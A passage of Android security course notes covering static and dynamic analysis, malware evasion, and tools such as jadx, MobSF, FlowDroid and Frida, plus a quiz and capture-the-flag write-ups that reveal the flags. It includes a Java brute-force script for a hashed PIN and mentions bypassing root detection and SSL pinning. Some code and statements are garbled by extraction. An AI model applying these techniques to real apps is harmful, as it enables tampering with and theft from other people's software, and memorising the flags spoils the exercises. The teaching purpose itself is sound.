a. Obtaining the Dalvik bytecode from the machine code b. Obtaining the Java source code from the Dalvik bytecode c. Obtaining the assembly code from a shared object file

### 9 STATIC AND DYNAMIC ANALYSIS (LECTURE 7)

In reverse engineering, there is no real guidance other than experience and learning by doing. According to the specific scenario we want to analyze, we will explore different techniques and approaches. Usually, these questions can guide us towards our goals:

- What does the app do?
- When we are provided the .apk file and try to play with it to get the functionalities of the app itself via installing
- How to attack the app?
- Start inspecting the entry points of the application (e.g. Manifest file) and see what the reachable points can be
- How does the app interact with network endpoints?
- Nowadays every app relies on network communication, and we want to understand the target IPs and URLs of apps
- How does it store confidential information?
- Understand which kind of data format and what data is sent/accessible to other apps
- Is there a specific functionality which can be abused?
- Something specific to the app itself and what can be exploited

Here are some generic suggestions:

- Top-down mentality
- Start with high-level understanding of the app's organization/functionality, then drill down on the tech details depending on your needs
- Start with the various entry points, the different functionalities, explore the app as a "user"
- Understand algorithms and server logic
- Perform attack surface analysis
- Keep a flexible mindset

Here we discuss the set of methodologies for analyzing applications.

- Static analysis: inspect the app *without running it* (it makes assumptions over the logic of code)
- Dynamic analysis: *run* the app *and check what it does* (it executes code and tries to prove them)

They are complementary to each other: taken independently are limited to the context. It’s important to understand *which* one to use and *when*.

![Image on page 72, not described yet](images/42dad54cf240.webp)

The approach would be *starting first from the static* analysis (having a general overview of the application inspecting source code) and *then the dynamic analysis* (confirming if performing actions, the correct app features were triggered).

It is recommended to use them both (you can use one where it is too simple/there is no need for both; for this course, we can use static analysis).

The key concept is learning when to switch between static and dynamic analysis.

Let’s give an *overview on static analysis*:

- Key point: you do not run the app
- You inspect it "statically"
- Inspecting the smali code and see the logic
- Using decompilation to see the source code
- Take the app, unpack it, check what's inside
- Manifest analysis, disassemble/decompile .dex, check .so files, etc.

Let’s also give an *overview on dynamic analysis*:

- Key point: you actually run the app
- If there are obfuscated values (random ones to hide the application logic), the static analysis does not work
- Via dynamic analysis, we can replace obfuscated values with real ones
- You want to know what's going on "at run-time"
- Actual values at run-time (useful when strings are obfuscated)
- Trace of API invocation
- Trace of syscalls

For this one, two main techniques are employed:

- Debugging
- You run the app and you "attach" a debugger (*requires source code*)
- You can ask debuggers a number of things
- Stop the execution when you reach point XYZ (breakpoints)
- Get the content of a specific field/memory location
- Single-step through instructions
- Helpful to understand the state/context at a given point
- Not every possible Android application can be debugged
- This is a way to control the execution of an app, but this does not inject malicious code
- Instrumentation
- Run the app in an "instrumented" environment to modify runtime execution
- Embed additional code into the program to gather data from it
- The edits are non-permanent; when you stop the app, everything is lost
- Every APIs invocation is traced
- Every network-related API invocation is traced + all their arguments
- Log all strings
- Dump additional information when specific conditions are met
- Note: too much info is not always good
- This holds because of complexity, overhead and processing time
- Many technical ways
- Modify the Android emulator, ART environment, the app itself
- Manual instrumentation vs. instrumentation frameworks
- But still, somehow it is still an open problem

The “manual” app modifications include the following:

- Bytecode injection
- Unpack the app, add extra functionality, pack the app
- Example:
- What's the value at run-time of variable X?
- Add proper Log invocations
- Usual trick

1. write your functionality in Java

2. get the smali

3. inject the smali

This approach will always be successful from mapping from bytecode to real code.

- There are several frameworks; the most famous one is *Frida* (see the next chapter here for more reference)
- It’s based on code injection, and it injects a JavaScript engine into a running process
- By default it requires *root*
- This because it needs to *ptrace* the target for code injection
- You can inject the "*frida-server*" directly into the target app (using as reference this)
- In both cases, it can be detected by the app instrumented

Over static analysis, we can determine a few pros/cons:

- Pros
- Initial general understanding
- What does the app do from an high-level perspective / "semantics"?
- Determine which points are interesting
- Answer questions such as: how can I reach a specific point?
- Find security vulnerabilities
- Cons
- Some values may be difficult to determine at static-analysis time
- String obfuscation, complex algorithms, etc.
- Some of them may not even be available
- Strings coming from the network, dynamic code loading, etc.

Over dynamic analysis, we can determine a few pros/cons:

- Pros
- Dump actual values at run-time
- Dump network traffic (both sent and received), no reconstruction needed
- Stop analysis at any-point and do context/memory inspection
- "Is this API ever invoked?", "With which arguments?"
- Verify that a security vulnerability is actually exploitable
- Cons
- Limited code coverage: Where should I click? Input to insert?
- How can I reach a specific point?
- Is what I'm seeing "bad"? Missing context!
- Reaching complete code coverage might be hard
- It can be evaded (app can understand it is under analysis / bypass it)

Researchers find malwares and bugs mostly by manual reverse engineering, but the goal would be making this automatic, finding everything automatically.

- This is actually really important, considering the huge scale of apps to analyze
- Given the quantity, there is not enough people to employ to analyze every possible app out there
- Researchers still find malware and vulnerabilities in popular apps

The program analysis involves again the two distinctions:

1) Static Program Analysis, which we can describe in two ways:

1. Manual: static reverse engineering, manual unpacking & inspection (code/smali code) 2. Automatic: detection of specific payload, signature-based matching, taint tracking, symbolic execution

- There are some common traits to make it automatic
- The app is not actually executed (hence, "static")
- "Scan" all possible paths (vs. "only one")
- While scanning the code, keep track of "relevant information”
- What "relevant info" is depends on the specific instance of static analysis
- Useful to answer
- Can X happen (when running the app)?
- Can I be sure that X never happens (when running the app)?
- Useful to extract "invariants"
- "Invariant" ⇔ a property that always holds when the app is run or executed
- Simple/scalable approaches
- "Quick" types of analyses that do not require significant resources
- Manifest analysis, simple API analysis / scanning, signature scanning
- YARA rules
- This is a tool aimed at helping malware researchers to identify and classify malware samples and creating descriptions of malware families
- The output is presented to the analyst and/or
- The output is fed to a classification engine based on machine learning
- Actual static program analysis
- Understanding code quality, finding bugs, thinking about optimizations, etc.

There is first the taint analysis, which conceptually tracks the flow of data within an Android application to determine how data from potentially untrusted sources can propagate through the application's components and reach sensitive operations or data storage.

Logically, we can describe it as follows:

- "Go through" the program/app you want to analyze
- Mark sources of specific data and determine where the sensitive information is
- If a register contains something "sensitive" (e.g., location data), "taint it"
- "location taint" ⇔ "value in register X may contain "info of type location"
- Propagate taint according to the operations performed on these objects

The following is a common use case:

- Q: Does this app send location information to a network end-point?
- Analysis
- Taint objects coming from location-related APIs ("sources")
- A *source* is a point where *sensitive information enters the system*
- If a tainted object reaches network end-point APIs ("sinks"), flag the app
- A sink is a point *where sensitive information is transmitted and exposed to external* *entities*, for example via network usage
- Popular "research" tool: FlowDroid

There is also symbolic execution, which analyzes the behavior of a program by representing and manipulating program inputs and states symbolically rather than concretely. Instead of using actual inputs, symbolic execution uses *symbols* or *variables* to represent the inputs and *explores various paths through* *the program* based on these symbols. Conceptually, we can describe:

- "Go through" the program/app you want to analyze
- When possible, keep track of "real" values / "concrete"
- When not possible, keep track of values "symbolically"
- Keep track of each operation on these objects in form of "symbolic expressions"

The following are common use cases:

- Q: which conditions should be satisfied for a branch ("if") to be taken?
- Q: what are the possible arguments API X is invoked with?

There are many problems however:

- Inherent trade-off between scalability and precision
- Achieving high precision in identifying tainted data often comes at the cost of scalability, and vice versa
- Precision is (usually) characterized by FP / FN
- FP: False Positive
- The analysis says, "X can happen" while, in fact, it cannot happen
- FN: False Negative
- The analysis says, "X will never happen", while, in fact, it can happen
- The semantics of FP/FN is analysis-dependent
- To achieve scalability, you cannot have a time-consuming task
- The much information is there, the heavier will computable get

Another problem which can occur is the *evasion*; malicious apps intentionally make use of code constructs to make static analysis challenging.

- Many techniques are used: reflection, dynamic code loading, string obfuscation, native code - How to statically deal with these tricks is an open research problem
- The current solution is to use hybrid approach with dynamic analysis

2) Dynamic Program Analysis, which we can describe in two ways:

- Manual: start & interact with app in instrumented environment, instrumented app, debugging
- Automatic: fully automated system that takes an APK, run it in an instrumented environment and track what it's doing
- There are some common traits to make it automatic
- The app is not actually executed (hence, "static")
- Usually: only "one path" at the time (all values are "concrete")
- Either the app or the environment is instrumented to track what happens
- It needs to address the "how to interact with the UI" problem
- Useful to answer
- Does X happen (when running the app)?
- "Can X happen?" of static analysis
- "Can I be sure that X never happens?" of static analysis
- Collect files accessed, network connections, IP addresses / URLs, APIs invoked, access of sensitive info (location, contacts, etc.), UI usage

We have already seen the underlying techniques of this kind of analysis:

- Debugging
- Instrumentation
- app rewriting / repackaging
- environment instrumentation
- *xposed, frida*
- UI interaction (examples of tools which can be used)
- monkey runner
- uiautomator
- Analysis usually builds on top of these blocks

There are also problems in these cases, but the key one is limited code coverage:

- Dynamic analysis only sees what it "reaches"
- If the malicious piece code is not even reached, dynamic analysis will not see it
- In the general case: it's difficult to "explore" everything
- Compare with static analysis that (in principle) covers "all paths"

Also, a bunch of common tough questions extremely hard to answer:

- On which button should the analyzer click to reach X?
- What are the conditions to reach X?
- What should be the environment set to?

A problem which also affects dynamic analysis is *evasion*, so malicious actors try to circumvent detection or analysis mechanisms in many ways.

- This can occur while analyzing malware
- Malware uses "code coverage" problem to its benefit, so not all code will be inspected because you never see the malicious behaviour
- Intentional use of "difficult-to-satisfy" conditions
- Time bombs: functionality X only runs at a specific time constraint
- This "time constraint" will likely NOT be satisfied during the tests / analysis
- Many variants: location bombs, SMS bombs, env bombs, logic bombs
- Here, bomb means triggering specific functionalities based on the specified condition present here
- Malware apps attempt to determine whether they are "under analysis"
- Emulator-related checks: if emulator ⇒ don't do anything
- Rationale: real users don't use emulators; Google Bouncer does
- Motion-based: no motion during the analysis (because it's all fake)
- Emulators may not accurately simulate device motion, as it is often scripted or simulated
- Is the app repackaged/instrumented? Is debugger/xposed/frida running?
- Is the environment "too clean"? Distinguish real user vs. analysis system
- Idea: pre-populate address book, photo album, SMS messages, files, ...
- A real user's device typically has data like contacts, photos, SMS messages, and files, so a malware checks their presence to understand the nature of the device

Just to give a flavor over the most famous tool to perform static analysis, which is *jadx*, simple and to access the whole resources (left); the name of classes are randomized often inside randomized classes (right):

![Image on page 78, not described yet](images/36da5f9215b4.webp)

![Image on page 78, not described yet](images/3c7040c289ee.webp)

This tool can have both a GUI or a CLI interface; both are powerful and serve their purpose fairly well. Some good guidance on this here and here.

1) Among the following ones identify which is NOT a limitation for a static analysis approach: a. Reflection b. Amount of app's code c. Dynamic code loading d. Obfuscated strings e. Obfuscated code

The code is loaded at runtime, and this can be used to study app behavior. Obfuscated strings and code are limitations over code understanding. Inside Android Studio we have Proguard, which is a obfuscator over code and makes it hard for attackers.

Reflection is not really a limitation (can still be an issue over static analysis) because you see the name of class in clear and you can still study over it, it’s instead a limitation for dynamic approach.

The app’s code might be a limitation if it’s very heavy.

2) Among the following ones identify which one is a limitation for a dynamic analysis approach: a. Reflection b. Obfuscated strings c. Obfuscated code d. Dynamic code loading

As said above, this happens at runtime and may be a problem.

3) Debugging means: a. that you insert new source code in the app which is going to be executed at runtime b. that you insert new smali code in the app which is going to be executed at runtime c. that you have a debugger running in a different process of the app's one and that one injects interrupt signals to stop the execution of the app and inspect the runtime values of its memory

Debugging does not inject code or other behavior inside an app, it justs sends interrupts signals.

4) Instrumentation means: a. that you inject new code in the app at runtime b. that you trace all the APIs invoked by an app c. that you stop the runtime execution of the app and modify its variables values

It needs to have the code beforehand, because you monitor an app by adding code checks at different times over app behavior. The second option is right, but it’s a subcase over the first one. This can be also called control flow analysis.

5) Taint analysis is used for... a. tracking the flow of sensitive data within an app b. intercepting the communication between different app's components c. intercepting the communication between two apps

All options are correct, but we are tracking the flow of data, which makes us understand the communication meaning. We track the variables actually, or even intents, just to check what APIs are invoked in cases. This can be also called data flow analysis. A useful tool is FlowDroid on this.

6) Symbolic execution is generally used for... a. build a general model based on input variables that could lead to the execution of different paths in the app b. trace the sensitive data flow within an app c. trace the APIs invoked by an app

It comes usually with fuzzing, in which you bruteforce all possible inputs over a program. This is a software testing technique that involves modeling and providing invalid, unexpected, or random data as inputs to a computer program. The goal of fuzzing is to discover vulnerabilities, bugs, or security issues by observing how the targeted software handles these unexpected inputs.

7) Code coverage is: a. the amount of code available inside an app b. the amount of code inside an app that you are able to execute c. the amount of code dynamically loaded by an app at runtime

8) Which technique is used for evading static analysis? a. smali code b. Java/kotlin source code c. native code

The key point is that native code is not analyzed, which is machine code that directly represents the instructions executed. For the others, smali is human-readable, but it’s readable and Java/Kotlin code can be interpreted by static analysis tools.

9) A malware can bypass dynamic analysis techniques by: a. dynamically loading new code at runtime b. detecting that it is under debugging/instrumentation and thus hiding its malicious behaviour c. using encrypted network traffic

10) Any assumption that is acquired through a static analysis: a. is always true b. should be validated through a dynamic analysis c. is always false

#### 9.2 CHALLENGE 7 – BABYREV

Challenge description:

*The career of every reverser starts with a babyrev chall. Here is yours.*

Solution

You can install many tools here, like *jadx.*

To install jadx and have it accessible as a command in the terminal on Ubuntu, follow these steps: First, you'll need to download jadx. You can download it from the official GitHub repository: https://github.com/skylot/jadx/releases

After downloading, extract the archive to a suitable location on your system. You can use the command line for this. Replace \`/path/to/destination\` with your desired destination folder:

- *tar -xvzf jadx-\<version\>.tar.gz -C /path/to/destination*
- You'll want to set up environment variables for jadx. You can do this by modifying your \`~/.bashrc\` file. Add the following line at the end of the file, replacing \`/path/to/jadx\` with the actual path to the jadx directory:
- *export PATH=\$PATH:/path/to/jadx/bin*

Make sure you save the file after editing. You can do this with a text editor, such as \`nano\`:

- *nano ~/.bashrc*

Then, add the line, save the file and run:

- *source ~/.bashrc*

To verify that JADX is installed correctly and accessible as a command, open a new terminal window and type:

- *jadx*

You should see the jadx command-line interface (same procedure for *jadx-gui*).

Also, you can install *apktool* via *sudo snap install apktool*

And simply run:

```
•  apktool d app.apk -o output
•  apktool b output -o patched.apk
```

- Used for repackaging attacks

Here, if you use *jadx-gui*, you will see a lot of files, classes and stuff organized, while *jadx-cli* will simply create an output folder for you to inspect; *apktool* will do the same as the cli.

You can see, for example launching the command

```
•  jadx -d out babyrev.apk
```

(don’t mind if it says there are errors).

You will find some classes which are interesting:

![Image on page 82, not described yet](images/ae9de5eb8c04.webp)

The *r.java* file is not interesting, while the *MainActivity* only checks the flag, giving a simple widget to see if text changed, otherwise it simply prints “Invalid flag” or “Valid flag”. Given *BuildConfig* does nothing apart from setting the application ID let’s inspect the *FlagChecker.java*, I’d say.

The *FlagChecker* class has three functions:

1. The *CheckFlag*, in which we understand:

- it starts with FLAG{scientia
- it is alphanumeric, at least combining both uppercase and lowercase chars with a regex at the end
- it’s 27 chars long
- 12th character (a) is equal to 21st character (a)
- the 13th and 22nd characters must be underscores ('\_')
- the last character of the flag must be '}'.
- there is a check equal to cBgRaGv

2. The *CheckFlag*, in which we understand: the *getX, getY, getZ* which are used inside last of FlagChecker to make some mess

This part makes something like: *getX() -\> 2* *getY() -\> 3* *getZ() -\> 4* *charAt((int) pow(2,2) + pow(2,3)) == charAt( pow(4,2) + 5.0d)* *4 + 8 == 16 + 6* *12 == 22* *a == a* *&& flag.toLowerCase().charAt((int) (Math.pow((double) getX(), (double) getX()) + Math.pow((double) getX(),* *(double) getY()))) == flag.toLowerCase().charAt((int) (Math.pow((double) getZ(), (double) getX()) + 5.0d))* */r == char(13)* */n == char(9)* *bam(flag.substring((int) (Math.pow((double) getZ(), (double) getX()) - 2.0d), ((int) Math.pow((double)* *getX(), (double) (getX() + getY()))) - 10)).equals("cBgRaGvN")* *cBgRaGvN* *pOtEnTiA* *0 1 2 3 4 5 6 7 8 9 10 11 12* *a b c d e f g h i j k l m* *n o p q r s t u v w x*

3. The third method creating the regex of upper/lowercase chars

On the last *checkFlag* code part, it simply makes some random calculation over powers, but don’t get distracted; it simply says that the part from 14th character up to the 22nd will be substituted with the combined lower/upper case regex transformation.

Now, for the last part: the bam function in the provided code performs character transformations based on the position of characters in the alphabet. Here's an explanation of how it works:

1. The function processes each character in the input string s one by one.

2. If the character is in the range 'a' to 'm' (lowercase letters from 'a' to 'm'), it increments its Unicode value by 13, effectively shifting it to the second half of the lowercase alphabet.

3. If the character is in the range 'A' to 'M' (uppercase letters from 'A' to 'M'), it also increments its Unicode value by 13, shifting it to the second half of the uppercase alphabet.

4. If the character is in the range 'n' to 'z' (lowercase letters from 'n' to 'z'), it decrements its Unicode value by 13, moving it to the first half of the lowercase alphabet.

5. If the character is in the range 'N' to 'Z' (uppercase letters from 'N' to 'Z'), it decrements its Unicode value by 13, moving it to the first half of the uppercase alphabet.

Here’s how it works here:

- 'c' becomes 'p':
- 'c' (ASCII value 99) + 13 = 'p' (ASCII value 112)

2. 'B' becomes 'O':

- 'B' (ASCII value 66) + 13 = 'O' (ASCII value 79)

3. 'g' becomes 't':

- 'g' (ASCII value 103) + 13 = 't' (ASCII value 116)

4. 'R' becomes 'E':

- 'R' (ASCII value 82) + 13 = 'E' (ASCII value 69)

5. 'a' becomes 'n':

- 'a' (ASCII value 97) + 13 = 'n' (ASCII value 110)

6. 'G' becomes 'T':

- 'G' (ASCII value 71) + 13 = 'T' (ASCII value 84)

7. 'v' becomes 'i':

- 'v' (ASCII value 118) - 13 = 'i' (ASCII value 105)

8. 'N' becomes 'A':

- 'N' (ASCII value 78) - 13 = 'A' (ASCII value 65)

Up to now, we have:

*FLAG{scientia\_pOtEnTiA*

We know it ends with a curly bracket, anyway, we still have to analyze:

- *new StringBuilder(flag).reverse().toString().toLowerCase().substring(1).startsWith(ctx.getString(R.string.last\_part))*

It’s in reverse order and lowercase. Note the first substring starts with a value located on the resources and it must be a last string, it seems.

If we navigate into "babyrev.apk-\>Resources-\>resources.arsc-\>res-\>values-\>strings.xml".

We know the location thanks to "R.string", which retrieves it there. We then locate the string under the keyword "last\_part" which has the following value "tse", so it’s in reverse and it’s gotta be “est”.

The part:

- *flag.substring(5, flag.length() - 1).matches(getR()))* simply says the flag must have alternating upper/lower case, starting with uppercase (so, first a uppercase and then a lowercase char, up to the end from the 5th char).

```
And so the flag is: FLAG{ScIeNtIa_pOtEnTiA_EsT}
```

### 10 MOBSF DEMO, TAINT ANALYSIS, FLOWDROID DEMO

(Note: such tools will not be present in exam or in laboratory, they’re only explained for the sake of teaching)

The first we’re going to see is Mobsf (references here and here), one of the most used frameworks to perform a long analysis over each .apk file. It provides all information in a report about interpreting the .apk file, activities, processes. This is defined as “an automated, all-in-one mobile application pentesting, malware analysis, and security assessment framework capable of performing static and dynamic analysis.”

This is a preview of its interface:

![Image on page 85, not described yet](images/6d9e9796495d.webp)

Every class gets disassembled in a *.smali* file and you can see the mapping between classes and objects. Here, one can see the signatures, the permissions and check danger/security level, network security. Tamper the code with edits can break the signature; on old devices, there may be many problems, given the running in those systems and then open to more attacks.

A straightforward guide to set it all up:

- Clone from the MobSF Github repository by running the following command

```
▪ git  clone  https://github.com/MobSF/Mobile-Security-Framework-
   MobSF.git
```

- Enter the folder from Github that has been cloned before

```
▪ cd Mobile-Security-Framework-MobSF
```

- Run the command (if file executable)

```
▪ ./setup.bat or ./setup.sh
```

An easy step in running MobSF is to enter the previous installation folder and run the following command:

```
run.bat 127.0.0.1:8000
```

Then, access the IP address and port on the browser.

There is also another interesting tool, which is RiskInDroid (Risk Index for Android), a tool for quantitative risk analysis of Android applications written in Java (used to check the permissions of the apps) and Python (used to compute a risk value based on apps' permissions)

Unlike other tools, RiskInDroid (reference here) does not take into consideration only the permissions declared into the app manifest, but carries out reverse engineering on the apps to retrieve the bytecode and then infers (through static analysis) which permissions are actually used and which not, extracting in this way 4 sets of permissions for every analyzed app:

- Declared permissions - extracted from the app manifest
- Exploited permissions - declared and actually used in the bytecode
- Ghost permissions - not declared but with usages in the bytecode
- Useless permissions - declared but never used in the bytecode

To make an app debuggable, it has to be specified as tag inside the Manifest and this can lead to more vulnerabilities. Inside the analysis, one can see if the app was virtualized or not, via an emulator or a legitimate application.

Inside the tool, there is also *Quark Engine*, which is an open-source software for automating analysis of suspicious Android application. The goal of Quark Script aims to provide an innovative way for mobile security researchers to analyze or pentest the targets; it defines itself as a “malware scoring system” but gives overview over the malicious nature of the app and what it actually does.

Taint analysis analyzes the flow of information inside the app and to do that we use a tool called *Flowdroid*. It can be used to track the creation and use of “tainted” data (both sensitive/dangerous); this is smarter than the static analysis performed by MobSF.

In this case, we specify:

- Sources – Who taint the data
- Sinks – Who use the tainted data

The taint analysis finds connections between the two.

Consider in this case field taint propagation:

![Image on page 86, not described yet](images/34c2692b023c.webp)

In this case we create an intent, retrieve data from an unspecified source, add this data to the intent, send the intent to a referred location externally and possibly unsecure, then retrieve data – leaks are present thanks to sinks.

Specifically, Flowdroid is a static taint analysis tool, analyzing compiled apks (acting at bytecode level). This is widely used in academia as well as industry, both used as library or standalone tool. The tool itself is a .jar file (needs also the android.jar file), while needing a .txt configuration with the list of sources and sinks.

Concretely, it just specifies you which is the source, and which is the sink, without wasting any time finding on your own the possible leakage of data – this can be really good in the real-world scenario.

An example of command can be:

```
java -jar soot-infoflow-cmd/target/soot-infoflow-cmd-jar-with-
dependencies.jar \
    -a <APK File> \
    -p <Android JAR folder> \
    -s <SourcesSinks file>
```

The very last lines of output locate the specific sink/source problems. But what is the problem, I hear you ask. The malicious app won’t get the permission declared, but it can be used to leak data because it gets intercepted.

An example in this showed a class which executes a SQL query; anyway, this can be open to SQL Injection.

In the Moodle, inside the “demo” folders, you will find:

#### -  The Taint Analysis slides (link on Moodle part of Flowdroid here)

#### -  The Flowdroid pdf explained step by step (link on Moodle here)

#### -  The MobSF pdf explained step by step (link on Moodle here)

#### 10.1 CHALLENGE 8 – PINCODE

Challenge description:

Give me the PIN, I'll give you the flag.

Solution

As the other time, we will use *jadx*, this time over the GUI for a change and just to make you see everything. You will see the following classes:

![Image on page 87, not described yet](images/2d253d676323.webp)

If you inspect the MainActivity, you see already a flag in clear:

```
public String getFlag(String pin) {
        return "FLAG{in_vino_veritas}";
    }
```

Carefully inspect the whole code: already, inside the *onCreate* there is a check over performance and check over pin widgets and a call to a strange symbolic with lambda, with an overly long name.

This seems associated with the click of a button, retrieves text from a widget and checks pin, validating the input pin and checking if flag matches.

There is also a strange external class, which reflects the long method name.

The other thing to be interested in is the PinChecker class, in which we can see an hashing of the pin using MD5 and if this is equal to a certain hash (d04988522ddfed3133cc24fb6924eae9) then it’s good; below there is a simple hex conversion into string function.

The important info we get is the PIN must be 6 chars:

```
    public static boolean checkPin(Context ctx, String pin) {
        if (pin.length() != 6) {
            return false;
        }
```

We know already MD5 is a hashing function and can take a lot of time to bruteforce properly; we will take the approach of taking the code, pasting it and executing it in order to see what then PIN can be. Maybe with bruteforcing we can be lucky (this is very time consuming, given has is a one-way formula, so if you know the formula, you can bruteforce all numbers until you get close to the original number, but otherwise you can’t do much).

You can create a class like the following one: import java.security.MessageDigest;

```
public class PinBruteForce {
public static void main(String[] args) {
String targetHash = "d04988522ddfed3133cc24fb6924eae9";
for (int i = 0; i <= 999999; i++) {
```

String pin = String.format("%06d", i); // Assuming 6-digit PIN

```
String hash = hashPin(pin);
```

![Image on page 88, not described yet](images/b9a11583029e.webp)

```
private static String hashPin(String pin) {
try {
       byte[] pinBytes = pin.getBytes();
```

MessageDigest md = MessageDigest.getInstance("MD5");

```
        for (int i = 0; i < 25; i++) {
                 for (int j = 0; j < 400; j++) {
               md.update(pinBytes);
                      pinBytes = md.digest().clone();
}
                        }
        return toHexString(pinBytes);
} catch (Exception e) {
       System.err.println("Exception while hashing pin");
return null;
            }
}
private static String toHexString(byte[] bytes) {
        StringBuilder hexString = new StringBuilder();
                 for (byte b : bytes) {
                        String hex = Integer.toHexString(b & 0xFF);
                                    if (hex.length() == 1) {
                              hexString.append('0');
                                    }
               hexString.append(hex);
                        }
        return hexString.toString();
            }
}
```

After almost 30 minutes (26 on my machine), you find:

Found PIN: 703958

If we implement in a class like this, you can see we find the correspondence and we call the flag correctly: import java.security.MessageDigest;

```
public class HelloWorld {
public static void main(String[] args) {
// Example usage
String pin = "703958";
try {
       byte[] pinBytes = pin.getBytes();
        for (int i = 0; i < 25; i++) {
                 for (int j = 0; j < 400; j++) {
                     MessageDigest md = MessageDigest.getInstance("MD5");
               md.update(pinBytes);
                      pinBytes = md.digest().clone();
                        }
            }
       boolean isValidPin =   toHexString(pinBytes).equals("d04988522ddfed3133cc24fb6924eae9");
       System.out.println("Is PIN valid? " + isValidPin);
            if(isValidPin) {
```

![Image on page 90, not described yet](images/5280eb2a212f.webp)

```
public static String toHexString(byte[] bytes) {
        StringBuilder hexString = new StringBuilder();
        for (byte b : bytes) {
                String hex = Integer.toHexString(b & 0xFF);
                        if (hex.length() == 1) {
                       hexString.append('0');
                        }
               hexString.append(hex);
            }
        return hexString.toString();
}
```

![Image on page 90, not described yet](images/4bd1d3cb9d6d.webp)

To speed up the brute-force process using Java multithreading, you can parallelize the task by assigning different ranges of PINs to different threads. Each thread will be responsible for checking a subset of PINs, and this can significantly reduce the overall execution time.

#### 10.2 CHALLENGE 9 – GNIRTS

Challenge description:

"You're entering a world of pain" \[cit.\]

Solution (Note: I tried it myself for fun with *MOBSF*, for the exam use *jadx* regularly)

Uploading the file in *MOBSF*, we can see it has 1 activity and 1 provider, and an unknown permission, which

```
is com.mobiotsec.gnirts.DYNAMIC_RECEIVER_NOT_EXPORTED_PERMISSION.
```

Instead, we can see interesting APIs already called.

![Image on page 90, not described yet](images/c281aa39d2e9.webp)

We can see also vulnerabilities over the certiifcates in debug and prone to collision, while also being open to debug/not open to anti-VM code.

Also, let’s launch: *\>* jadx -d out gnirts.apk

We already know where to go at this point (folders: out/sources/com/mobiotsec/gnirts). Inspecting the code, we can understand many things:

```
•  the flag has the usual format FLAG{}
```

- there is a substring in the middle of 26 chars (from 5 to 31)
- at indexes 8/15/21 is split with hyphens (because we know it’s 135 divided in 3 indices)
- this is split in base64
- there is some purposefully placed mess like (bim/bum/bam) over chars, where each one respects a regex
- bim controls lowercase chars
- bum controls uppercase ones
- bam controls alphanumeric ones
- again, hashing at the end as a function

We know the string is 135 chars. Inside */out/resources/res/values* in the jadx decompiled app, we can find:

```
<string name="ct1">xwe</string>
<string name="ct2">asd</string>
<string name="ct3">uyt</string>
<string name="ct4">42s</string>
<string name="ct5">70 IJTR</string>
<string name="flag" />
<string name="k1">53P</string>
<string name="k2">,7Q</string>
<string name="k3">8=A</string>
<string name="k4">yvF</string>
<string name="k5">dxa</string>
<string name="m1">slauqe</string>
<string name="search_menu_title">Search</string>
<string name="status_bar_notification_info_overflow">999+</string>
<string name="t1">82f5c1c9be89c68344d5c6bcf404c804</string>
<string name="t2">e86d706732c0578713b5a2eed1e6fb81</string>
<string name="t3">7ff1301675eb857f345614f9d9e47c89</string>
<string name="t4">b446830c23bf4d49d64a5c753b35df9a</string>
<string
name="t5">1b8f972f3aace5cf0107cca2cd4bdb3160293c97a9f1284e5dbc440c2aa7e5a
2</string>
```

The me function checks if the two hashes are equal and then reverses the string:

```
me -> check if two hash are equals
me = stringCompare(context, string, string)
private static boolean me(Context ctx, String s1, String s2) {
   Log.e(TAG, "s1: " + s1 + " s2: " + s2);
   try {       // "slauqe"
       return ((Boolean)
s1.getClass().getMethod(r(ctx.getString(R.string.m1)),
Object.class).invoke(s1, s2)).booleanValue();
// r_reverse_the_string(slauqe) --> equals
```

The dh function simply creates an hash based on the string and converts it into hex. The gs function takes the string and returns it literally (from ct5 = 70 IJTR up to k5 = dxa).

The right track to follow would be decrypting t1 up to t4, as seen from here:

```
if (me(ctx, dh(gs(ctx.getString(R.string.ct1),
ctx.getString(R.string.k1)), ps[0]), ctx.getString(R.string.t1)) &&
me(ctx, dh(gs(ctx.getString(R.string.ct2), ctx.getString(R.string.k2)),
ps[1]), ctx.getString(R.string.t2)) && me(ctx,
dh(gs(ctx.getString(R.string.ct3), ctx.getString(R.string.k3)), ps[2]),
ctx.getString(R.string.t3)) && me(ctx, dh(gs(ctx.getString(R.string.ct4),
ctx.getString(R.string.k4)), ps[3]), ctx.getString(R.string.t4))) {
```

The *t1-t4* part seems like an MD5 hash. Using infact https://www.md5online.it/index.lm:

```
-  t1 = sic
-  t2 = parvis
-  t3 = magna
```

For the latest one, it’s also MD5, but this site finds it: https://www.dcode.fr/md5-hash

```
-  t4 = 28jAn1596
```

We also know sic-parvis-MAGNA-28jAn1596 is the combination

The latest part it’s also an hash, which is created selected literally over the algorithm SHA-256 algorithms. So, the flag would be:

```
-  FLAG{sic-parvis-MAGNA-28jAn1596}
```

If you do the SHA-256 of that, you infact find:

```
-  1b8f972f3aace5cf0107cca2cd4bdb3160293c97a9f1284e5dbc440c2aa7e5a2
```

### 11 FRIDA/JAVA NATIVE CODE (JNI) DEMOS

(Note: such tools will not be present in exam or in laboratory, they’re only explained for the sake of teaching)

Frida is a dynamic instrumentation toolkit for developers, reverse-engineers, and security researchers. What this means in simple language is that it can hook function calls made by an application and modify them at runtime. Using this we can easily bypass security checks like root detection and SSL Pinning. It is also possible to get encryption keys which may be used for encrypting data in the application.

It also has a lot of documentation, contrary to other tools and has already the logic for injection at runtime (not editing the original APK), attaching hooks to specific parts of code (when you close Frida, the edits are not permanent and will be lost). Here you can find a quick installation guide (also a very good one here).

If you want to use Frida:

- you can’t use root/Google APIs on the device used in emulator, so one needs to install an emulator device without Google APIs
- the APIs must be written only in JavaScript for some reason

We want to specify the class/the object we want to get/retrieve and when we interact with the app, we inject the hook, and this will be visible on the emulator running via shared preferences usage (which allow to access/modify data over classes/apps). This will allow also to overload code writing code over existing one, allowing us to pass checks and do stuff pretty easily.

Link to the whole code example: (which will probably never work, like it happened to Losiouk and also me, but in case here you go)

For the native code part, it’s usually made using Android Studio and selecting the proper option to do so. While Java uses .dex files, the shared object files are .so and it uses the lib folder. Using native code, we have to compile the library to have it compatible with the phone version. The native methods have as their identifying keyword “native” and their logic revolves around the library loading.

- The code that is written here can be made in C/C++ and have to interact with the JNI to bridge between the two. It usually bonds with the class it is made around. The libraries are created statically, while the code gets loaded dynamically. This gets usually called as a normal method and the logic is written in C.
- From C to access Java objects, reflection must be used. It uses an *env* object, which acts as a bridge between the two

We use tools like Ghidra, treating the shared libraries (guide for that here) as binary code (powerful in decompilation), or even IDA, when you will see the assembly code when decompiled (guide for that here).

### 12 ANDROID MALWARES: EXAMPLES AND TECHNIQUES (LECTURE 8)

Malware is software with a malicious intent and each one has relation with security vulnerabilities:

